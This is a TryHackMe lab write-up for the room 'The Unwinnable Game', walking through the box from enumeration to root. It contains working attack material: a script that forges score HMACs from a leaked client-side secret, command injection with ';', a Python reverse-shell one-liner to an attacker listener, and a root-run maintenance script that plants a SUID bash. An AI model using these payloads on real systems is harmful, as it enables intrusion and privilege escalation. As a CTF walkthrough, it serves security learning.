# The Unwinnable Game 

## Room Information

| Field               | Details                                               |
| :------------------ | :---------------------------------------------------- |
| **Platform**        | TryHackMe                                             |
| **Room Name**       | The Unwinnable Game                                   |
https://tryhackme.com/room/sq1-the-unwinnable-game-se4d

---
![](Attachment/banner.png)
## Enumeration

### Nmap Scan

Service and version enumeration reveals SSH on port `22` and a Python Werkzeug HTTP server on port `31337` hosting the **Cypher Creek Ransom Portal**:

```text
PORT      STATE SERVICE REASON         VERSION
22/tcp    open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 e6:2a:47:4d:55:91:08:b9:43:6b:d1:6f:ef:34:77:bf (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBGg2YlMBEtR3pqyjY1DNE7asTRhPXAy+IfRTso9rWc0khfUPBNv6jbov6AiuQig79BOg5be/D+EqgJUZfPtIz4k=
|   256 1a:46:30:70:32:da:0a:51:69:dd:50:2e:a6:f8:40:63 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO6qqJ3hpbWK8qzaB7h/7hFRRkerySXLrFvfdNfmUsM5
31337/tcp open  http    syn-ack ttl 62 Werkzeug httpd 3.1.9 (Python 3.12.3)
| http-methods: 
|_  Supported Methods: HEAD OPTIONS GET
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
|_http-title: Cypher Creek Ransom Portal
```

### Web Application & Client-Side Analysis

Inspecting the web application source reveals two client-side JavaScript files loaded by the portal:

```html
<script src="/static/sha256.js"></script>
<script src="/static/game.js"></script>
```

#### Hardcoded Secret Exposure

Analysis of `/static/game.js` uncovers a **hardcoded HMAC secret** exposed in client-side JavaScript:

```javascript
const SCORE_SECRET = "yeti-******-******-numbers";
```

The application uses this secret to compute an HMAC-SHA256 signature over the final score:

```javascript
const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
```

Specifically, the signature is generated using:
- **Secret key:** `yeti-******-******-numbers`
- **Message:** `String(finalScore)` (the final score)

---

## Exploitation & Initial Access

### Forging the Score Signature

Because `SCORE_SECRET` is exposed on the client side, valid HMAC-SHA256 signatures can be forged for arbitrary score values using Python:

```python
import hmac
import hashlib

secret = b"yeti-******-******-numbers"
score = "100"

signature = hmac.new(
    secret,
    score.encode(),
    hashlib.sha256
).hexdigest()

print("Score:", score)
print("Signature:", signature)
```

Capture the reqest and modify with the score and signature to **win**.

Access to the Page, In search option : use `;` with the word given to run any command in machine
### Reverse Shell

A Python reverse shell payload is executed to establish an interactive Bash session back to the attacker's listener (`192.168.128.98:9001`):

```bash
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("192.168.128.98",9001));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'
```

---

## Post-Exploitation & Lateral Movement

### Local Enumeration

After gaining initial access, local enumeration checks `.bash_history`, the current user context, `user.txt`, and `/opt/cypher-stream`:

```bash
cat .bash_history
whoami
ls -al
cd ..
ls -al
cat user.txt
cd /opt
ls -al
cd cypher-stream
ls -al
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
exit
```

### Credential Derivation 
(`/opt/cypher-stream/keygen.py`)

Inspecting `/opt/cypher-stream/keygen.py` reveals an internal password rotation utility for the `operator` account:

```python
#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"


def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]


if __name__ == "__main__":
    print(operator_password())
```

The script deterministically derives the `operator` password by concatenating the machine's hostname with the hardcoded `ROTATION_SALT` (`ransommit-cypher-2026`) and taking the first 16 hexadecimal characters of the SHA-256 digest.

Running `python3 keygen.py` outputs the `operator` password, allowing lateral movement via `su operator`.

---

## Privilege Escalation to `root`

### Enumerating the `operator` Account

Checking the `operator` home directory reveals `README`, `maintenance/`, and `operator.txt`:

```text
operator@tryhackme-2404:~$ ls
README  maintenance  operator.txt
```

Reading `README` explains how privileged maintenance tasks are handled:

```bash
cat README
```

```text
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

Any executable script placed inside `~/maintenance/` is automatically picked up and executed with `root` privileges within a few seconds.

### Abusing `~/maintenance/` for SUID Bash

Create an executable script `~/maintenance/pwn.sh` that copies `/bin/bash` to `/tmp/rb` with the SUID bit set (`4755`) and copies `/root/root.txt` to `/tmp/root.txt` with world-readable permissions (`644`):

```bash
cat >~/maintenance/pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb
cp /root/root.txt /tmp/root.txt; chmod 644 /tmp/root.txt
EOF
chmod +x ~/maintenance/pwn.sh
```

Alternatively, using `printf`:

```bash
printf '%s\n' '#!/bin/bash' 'cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb' 'cp /root/root.txt /tmp/root.txt; chmod 644 /tmp/root.txt' > ~/maintenance/pwn.sh && chmod +x ~/maintenance/pwn.sh
```

### Root Shell & Flag Retrieval

Once the background job executes `~/maintenance/pwn.sh`, navigate to `/tmp` and invoke the SUID binary with `-p` to preserve the elevated effective UID:

```bash
cd /tmp
./rb -p
```

Verify elevated privileges:

```text
rb-5.2# id
uid=1002(operator) gid=37(operator) euid=0(root) groups=37(operator)
```

Retrieve the root flag:

```bash
cat root.txt
```

```text
THM{the_**********_too_soon}
```
